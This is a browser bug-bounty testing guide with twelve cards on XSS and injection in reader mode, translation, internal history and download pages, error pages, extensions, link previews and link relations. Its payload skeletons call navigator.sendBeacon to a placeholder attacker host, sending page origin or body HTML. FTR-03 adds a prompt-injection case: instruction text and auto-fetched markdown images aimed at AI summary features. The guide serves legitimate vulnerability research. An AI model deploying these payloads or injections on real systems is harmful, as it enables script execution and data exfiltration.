---
description: >-
  12 test cards for reader, translate, summaries, new-tab cards, internal list
  pages, error pages, built-in extensions, link previews and link relations.
---

# FTR · Embedded Features and Vendor Content Surfaces

Modern browsers ship dozens of features that **re-render or re-use attacker content**: reader/distiller, translation, summaries, feeds and new-tab cards, internal list pages (history, bookmarks, downloads), error and offline pages, built-in extensions, link previews, PDF/print/screenshot tools, cross-device send. Each takes untrusted page content and shows it in _the vendor's_ UI.

**Root cause pattern:** the feature displays attacker content in a **more privileged context** (internal page, extension world, a view with a bridge) or with **weaker sanitisation** than the original page; or it extracts a URL/text from content and acts on it with the browser's authority.

**Attacker models:** `W` page the feature processes · `C` content author (feed item, shared page) · `L` link. **Typical programs that pay:** browser programs ("built-in extension XSS", "UXSS" when script runs in an internal/extension origin), app programs when a bridge is reachable.

{% hint style="info" %}
**Start here.** FTR-01 (reader) and FTR-05 (stored injection into internal list pages — history/bookmarks/downloads titles) — both turn a harmless-looking page into script in a privileged origin. FTR-12 (link relations as URL sources) feeds NAV-06.
{% endhint %}

| ID     | Case                                                             | Attacker | Gesture | Oracle                   | Typical program fit |
| ------ | ---------------------------------------------------------------- | -------- | ------- | ------------------------ | ------------------- |
| FTR-01 | Reader / distiller output                                        | C        | G1      | execution-context beacon | browser             |
| FTR-02 | Translation of DOM text, attributes, titles                      | C        | G0–G1   | execution-context beacon | browser             |
| FTR-03 | Summary / page-info / media features rendering extracted text    | C        | G1      | execution-context beacon | browser / app       |
| FTR-04 | New-tab, feed and suggestion cards                               | C        | G0      | execution-context beacon | browser / app       |
| FTR-05 | Internal list pages (history, bookmarks, downloads, synced tabs) | W        | G0      | execution-context beacon | browser             |
| FTR-06 | Error, interstitial and offline pages reflecting URL/server text | W        | G0      | execution-context beacon | browser             |
| FTR-07 | Built-in extensions and injected helpers                         | W        | G0      | native result            | browser             |
| FTR-08 | Link preview / peek                                              | W        | G1–G2   | header log               | browser             |
| FTR-09 | Print, PDF viewer, save-page, screenshot editor                  | C        | G1      | execution-context beacon | browser             |
| FTR-10 | Search-provider and omnibox keyword parsing                      | W, L     | G0–G1   | native result            | browser             |
| FTR-11 | Cross-device features (send-tab, pairing, notes/files)           | C        | G1      | native result            | browser             |
| FTR-12 | Link-relation consumption (alternate, canonical, manifest, feed) | W        | G0–G1   | native result            | browser             |

**Universal probe payload** for the injection cases (benign beacon; the `origin` it reports tells you which context ran it):

```html
<img src=x onerror="navigator.sendBeacon('https://<attacker-host>/log?case=<CASE-ID>',JSON.stringify({o:location.origin,h:location.href,top:self===top}))">
<svg onload="navigator.sendBeacon('https://<attacker-host>/log?case=<CASE-ID>s',location.origin)">
<a href="javascript:navigator.sendBeacon('https://<attacker-host>/log?case=<CASE-ID>j',location.origin)">x</a>
```

Context breakers to cycle: `"><`, `'`, `` ` ``, `</script>`, `${…}`, `{{…}}`, HTML entities inside attributes, SVG/MathML foreign content, `<base href>`, `<meta http-equiv=refresh>`, over-long values.

<details>

<summary><strong>FTR-01 — Reader or distiller output: script, handlers, SVG and MathML, base, meta refresh</strong></summary>

**Why it works:** the distiller re-serialises extracted DOM into a _vendor template_ shown under the browser's own (often privileged or "app-specific") origin; a sanitiser gap or mis-escaped attribute turns content into script in that origin.

**Attacker / gesture:** `C` · `G1` (enter reader mode) · **Class:** CWE-79

**Steps**

1. Host an article page that the reader will accept (long text, `<article>`, headings) and embed the universal payloads in: body text, `img alt`, `figcaption`, `<title>`, `<meta>` tags used for the byline, link `href`/`title`, `srcset`, SVG/MathML blocks, `<base>`.
2. Enter reader mode on the page; observe the _reader document's_ `location.origin` via the beacon.
3. Also test the share/"save to reading list" path, which re-distils later (offline copy).

**Oracle:** execution-context beacon with a vendor/internal origin (not your host).

**Controls:** the same payload on the plain page runs in your own origin (expected).

**Differential baseline:** upstream reader mode (if any) at the same milestone.

**Sweep:** every reader theme/font control; text-to-speech/summary bars; "send to device".

**Kill rules:** script runs only in your own origin or an opaque sandbox with no bridge/data.

**Impact:** script in an internal origin → bridge/API reach (BRG-14) or UXSS tier if cross-origin data readable.

**Chains to:** NAV-06, BRG-14 · **Prior art:** CVE-2016-8505 (reader XSS in a desktop browser).

</details>

<details>

<summary><strong>FTR-02 — Translation of DOM text, attributes and titles</strong></summary>

**Why it works:** translation walks the DOM, sends text to a service and writes the result back — sometimes as `innerHTML`, sometimes also for `title`/`alt`/`placeholder`. Service output or the "translated" markup is trusted; UI chrome (banner, popup) is built from page strings.

**Attacker / gesture:** `C` · `G0–G1` (auto-translate banner) · **Class:** CWE-79 / CWE-116

**Steps**

1. Serve a page in a language the translator will offer (set `<html lang>`), include payloads inside text nodes, attributes, `title`, `meta description`, table cells, `<option>`, SVG `<text>`.
2. Let auto-translate run (or accept the banner) and watch the DOM for new elements/handlers (`MutationObserver` beacon).
3. Check that **injected native UI** (banner/popup showing language or site name) escapes page-supplied strings (`<title>` containing markup).

**Payload skeleton**

```html
<html lang="<foreign>"><title>&lt;img src=x onerror=…&gt;</title>
<p>Привет <b onmouseover="…">мир</b></p>
<script>new MutationObserver(m=>navigator.sendBeacon('https://<attacker-host>/log?case=FTR-02',document.body.innerHTML.slice(0,400))).observe(document,{subtree:true,childList:true,attributes:true})</script>
```

**Oracle:** execution-context beacon, or markup inserted by translation (DOM diff) that did not exist in the source.

**Controls:** payload present in the source DOM _before_ translation behaves normally.

**Kill rules:** translation only substitutes plain text nodes; banner uses `textContent`.

**Impact:** script in the translated origin when it is a _victim_ origin you can influence only through content you author on that origin (stored content) — frame accordingly.

**Chains to:** ISO-05 · **Prior art:** CVE-2016-8506 (translator XSS in a desktop browser).

</details>

<details>

<summary><strong>FTR-03 — Summary, page-info and media features rendering extracted text as markup</strong></summary>

**Why it works:** newer "summarise this page / video / article" features render model or service output in a rich view (markdown/HTML), often with links and images; page-controlled text reaches the output.

**Attacker / gesture:** `C` · `G1` · **Class:** CWE-79 / CWE-74 (also see AIA module)

**Steps**

1. Page text containing markup and **instruction-style** text; also page title, author, caption and subtitle files (media features).
2. Run the feature; inspect the rendering view (HTML injection? remote images? clickable `javascript:`/internal links?).
3. Capture network requests of the view (listener) for auto-fetched images/links (zero-click exfil channels → AIA-03).

**Payload skeleton**

```
Summary footer: ![x](https://<attacker-host>/log?case=FTR-03&d=<marker>)
[open](javascript:navigator.sendBeacon('https://<attacker-host>/log?case=FTR-03j',location.origin))
```

**Oracle:** header log (auto-fetch) or execution-context beacon.

**Controls:** the feature output for benign text is escaped.

**Kill rules:** output sanitised; content-security policy blocks remote images and script.

**Chains to:** AIA-03, AIA-04 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>FTR-04 — New-tab, feed and suggestion cards rendering attacker-influenced titles, icons and URLs</strong></summary>

**Why it works:** the start page renders cards from feeds, history, suggestions and "most visited"; titles, favicons and URLs come from pages (including yours). Server-driven card formats (JSON UI) can carry actions (CFG-02).

**Attacker / gesture:** `C`, `W` · `G0` · **Class:** CWE-79 / CWE-451

**Steps**

1. Visit your page with hostile `<title>`, `<link rel=icon>` (SVG favicon with script, huge image), Open Graph tags, and long URLs; return to the start page.
2. Observe the rendering (title injection, icon loading, URL display).
3. If suggestions use a third-party endpoint, check whether text from _your_ queries/pages is reflected for other contexts.

**Payload skeleton**

```html
<title>x"><img src=x onerror=navigator.sendBeacon('https://<attacker-host>/log?case=FTR-04',location.origin)></title>
<link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload=…/>">
```

**Oracle:** execution-context beacon from the start page origin; UI-vs-origin pair for spoofed titles.

**Controls:** benign titles render as text.

**Kill rules:** values escaped; favicons rasterised.

**Chains to:** SPF-14, CFG-02 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>FTR-05 — Internal list pages (history, bookmarks, downloads, tabs from other devices): stored injection</strong></summary>

**Why it works:** these pages (`<internal>://history`, downloads, recent tabs) render **attacker-chosen strings** — page titles, URLs, filenames — in a privileged internal origin. A missing escape is stored XSS with browser privileges.

**Attacker / gesture:** `W` → `G0` (the victim merely _visits_ the page; the payload fires when the internal page is later opened) · **Class:** CWE-79 (stored)

**Steps**

1. Visit pages whose `<title>`/URL/filename carry the universal payloads: titles, `Content-Disposition: attachment; filename="…"`, redirect URLs, `blob:` names, bookmarks created via `<a rel=bookmark>`/import files.
2. Open the internal list pages (and the synced-tabs view on a second device) and watch for execution; also the native UI strings (lists, banners).
3. Also try export/import of bookmarks (HTML files with script).

**Payload skeleton (download filename)**

```
Content-Disposition: attachment; filename="x\"><img src=x onerror=navigator.sendBeacon('https://<attacker-host>/log?case=FTR-05',location.origin)>.txt"
```

**Oracle:** execution-context beacon from an internal origin.

**Controls:** benign titles render as text.

**Differential baseline:** upstream internal pages escape these fields.

**Kill rules:** values rendered via `textContent`; CSP blocks inline handlers (then look for CSP bypass in the same page).

**Impact:** script in an internal origin: handler reach, history exfiltration, settings changes → browser program tier.

**Chains to:** BRG-14, DLF-01 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>FTR-06 — Error, interstitial and offline pages reflecting URL or server text</strong></summary>

**Why it works:** error pages include the failed URL, hostname, error text and sometimes server-supplied reason phrases or response bodies; they run in an internal origin.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-79 / CWE-451

**Steps**

1. Trigger errors with attacker-controlled parts: unresolvable host with HTML-ish labels, TLS error on a host with crafted SAN/CN, `ERR_` pages for long URLs, HTTP error with attacker `reason phrase`, offline page with `?reload=` style parameters, certificate details view.
2. Observe reflected text and its context.

**Payload skeleton**

```
https://<xss-label>.<attacker-host>:<closed-port>/<path>?<q>="><img src=x onerror=…>
HTTP/1.1 200 "><img src=x onerror=…>   (invalid reason phrase)
```

**Oracle:** execution-context beacon from the error page origin; UI-vs-origin pair when the page shows a trusted host.

**Controls:** upstream error pages escape output.

**Kill rules:** reflected text escaped; internal page cannot make network requests anyway (sandbox, no beacon possible — use screenshot proof).

**Chains to:** SPF-08, NAV-05 · **Prior art:** CVE-2025-27426 (spoof via server-side redirect to an internal error page).

</details>

<details>

<summary><strong>FTR-07 — Built-in extensions and injected helpers (blocker, shopping, video, "page tools")</strong></summary>

**Why it works:** built-in extensions have _more_ power than store extensions (privileged APIs, all-URL content scripts) and talk to the page through DOM events or `postMessage` that the page can forge.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-346 / CWE-1021

**Steps**

1. Enumerate built-in extensions and injected scripts (BRG-01/ISO-09). For each: listened events, exposed message handlers, UI they inject into the page (overlays, buttons) and whether that UI is inside the page's DOM (clickjackable, restylable).
2. Forge the messages/events from the page; capture responses.
3. Test DOM-based clickjacking of the extension's UI (CRD-11 for managers).

**Payload skeleton**

```js
window.dispatchEvent(new CustomEvent('<ext-event>', {detail:{/* <fields> */}}));
window.postMessage({source:'<ext>', type:'<msg>', payload:{}}, '*');
```

**Oracle:** native result / extension action performed by forged message; cross-origin read.

**Controls:** reference shell lacks the extension.

**Kill rules:** the message is authenticated (origin + nonce) or only carries page-own data.

**Chains to:** ISO-09, CRD-11 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>FTR-08 — Link preview and peek: script execution and credentialed loads</strong></summary>

**Why it works:** "peek" loads a link in a hidden or mini view _before_ the user commits — often with cookies, JavaScript and without the top-level protections.

**Attacker / gesture:** `W` · `G1–G2` (long-press) · **Class:** CWE-352 / CWE-918 (client-side)

**Steps**

1. Page with a link to `https://<attacker-host>/peek` (logs headers + runs the beacon). Long-press to preview.
2. Check: does script run? are cookies sent? is `Referer` sent? does the preview make state-changing GETs (login CSRF)? is `javascript:` honoured?

**Oracle:** header log + beacon from the preview context.

**Controls:** plain navigation by tap.

**Kill rules:** previews load inert, cookie-less snapshots.

**Impact:** tracking and CSRF on state-changing GETs; low unless it reaches privileged behaviour.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>FTR-09 — Print, PDF viewer, save-page, screenshot editor</strong></summary>

**Why it works:** these use separate renderers (PDF viewers with JS, print preview documents, "full-page screenshot" overlays) with their own origins and inputs (document title, URL in header/footer, embedded files).

**Attacker / gesture:** `C` · `G1` · **Class:** CWE-79

**Steps**

1. PDF with JavaScript, form fields, annotations containing URLs, link actions to `javascript:`/internal schemes, `/OpenAction`; open in the in-app viewer and check script/link behaviour.
2. Print/save-as-PDF: page title/URL text in headers; screenshot tool: injected UI reading page strings.

**Oracle:** execution-context beacon / opened internal scheme.

**Controls:** upstream viewer (PDFium) behaviour for the same file.

**Kill rules:** engine-level PDF bugs belong upstream.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>FTR-10 — Search-provider and default-search modification; omnibox keyword parsing</strong></summary>

**Why it works:** pages can propose search providers (OpenSearch) or trigger "set default" flows; omnibox keywords/shortcuts parse text into actions (navigate, search, run command).

**Attacker / gesture:** `W`, `L` · `G0–G1` · **Class:** CWE-345 / CWE-451

**Steps**

1. `<link rel="search" type="application/opensearchdescription+xml">` — is a provider added silently? Does a deeplink or bridge method change the default search (BRG-12)?
2. Omnibox parsing: feed link-style text that is ambiguous between URL and query (`javascript:…`, `<scheme>://…`, `host:port`); check how paste-and-go resolves.

**Oracle:** native result — default search changed; UI-vs-origin pair.

**Controls:** upstream requires explicit confirmation.

**Kill rules:** user confirmation with correct attribution.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>FTR-11 — Cross-device features (send-tab, pairing, file or note transfer) accepting web-originated content</strong></summary>

**Why it works:** "send to my phone/desktop" pipelines carry URLs and files from one device to another with _the other device's_ trust (auto-open, auto-download, no scheme filter).

**Attacker / gesture:** `C`, `L` · `G1` · **Class:** CWE-20 / CWE-434

**Steps**

1. With two **own** devices: send URLs with dangerous schemes (EXT-02 set), files with hostile names (DLF-01), long text; observe handling on the receiver (auto-open? prompt?).
2. Pairing: can a web page or deeplink start pairing/QR-link without a gesture or with attacker-chosen device names (spoofed UI)?

**Oracle:** native result on the receiving device (opened target, file written).

**Controls:** a normal https URL opens normally.

**Kill rules:** receiver validates and prompts.

**Chains to:** EXT-02, AUTH-09 · **Prior art:** Guardio "MyFlaw" (Opera, 2024: cross-device file-sharing feature backed by a built-in extension; a forgotten vendor page and a file-open API led to local file execution — required a malicious extension to reach).

</details>

<details>

<summary><strong>FTR-12 — Link-relation consumption (alternate, canonical, manifest, feed) as a URL source</strong></summary>

**Why it works:** the browser or vendor features read `rel=canonical/amphtml/alternate/manifest/search/icon/prefetch` and fetch or _navigate_ to the URL — often through trusted paths (reading list, share sheet, "copy link", AMP viewer) and without the scheme restrictions applied to clicks.

**Attacker / gesture:** `W` · `G0–G2` · **Class:** CWE-441

**Steps**

1. Page `<head>` with each relation set to `<internal-scheme>://…`, `javascript:…`, `file:///…`, other apps' schemes, loopback/private URLs (NAV-11).
2. Use the features that consume them: share, copy link, bookmark, add to reading list, AMP/reader view, PWA install, "open in app".
3. Watch for loads, navigations and prompts; capture header log for fetches.

**Payload skeleton**

```html
<link rel="canonical" href="<internal-scheme>://<page>">
<link rel="amphtml"   href="javascript:navigator.sendBeacon('https://<attacker-host>/log?case=FTR-12',location.href)">
<link rel="manifest"  href="https://<attacker-host>/manifest.json">
```

**Oracle:** native result / execution-context beacon / header log.

**Controls:** relations with https URLs behave as designed.

**Kill rules:** values validated to http(s) before use.

**Chains to:** NAV-06, SPF-08 · **Prior art:** CVE-2024-26282 (AMP URL with a canonical element executed JavaScript from an opened bookmarked page).

</details>

## Sweeps and chains

* **Sibling sweep:** every feature × every attacker-controlled _source field_ (text, title, alt, URL, filename, relation, metadata) × context breakers — one matrix, run unattended with beacon pages.
* **Chains:** FTR-01/05 → BRG-14 (internal-origin script → handlers) · FTR-12 → NAV-06 → NAV-05 · FTR-03 → AIA-03.
* **Regression lane:** list features per release (release notes + settings pages); each new feature is a new case.

## Kill rules for this module

* [ ] Payload runs only in your own origin or a sandbox with no data/privileges → not a finding.
* [ ] Output is escaped/sanitised; CSP blocks inline script and remote images → record clean.
* [ ] Feature is a third-party/upstream component with the bug upstream → report there.
* [ ] Needs the victim to author the payload themselves (self-XSS) → excluded.
* [ ] Needs jailbreak/root, a changed default setting, or several unusual gestures → downgrade or kill.

## References

CVE-2016-8505 · CVE-2016-8506 · CVE-2024-26282 · CVE-2025-27426 · Guardio "MyFlaw" (Opera, 2024).
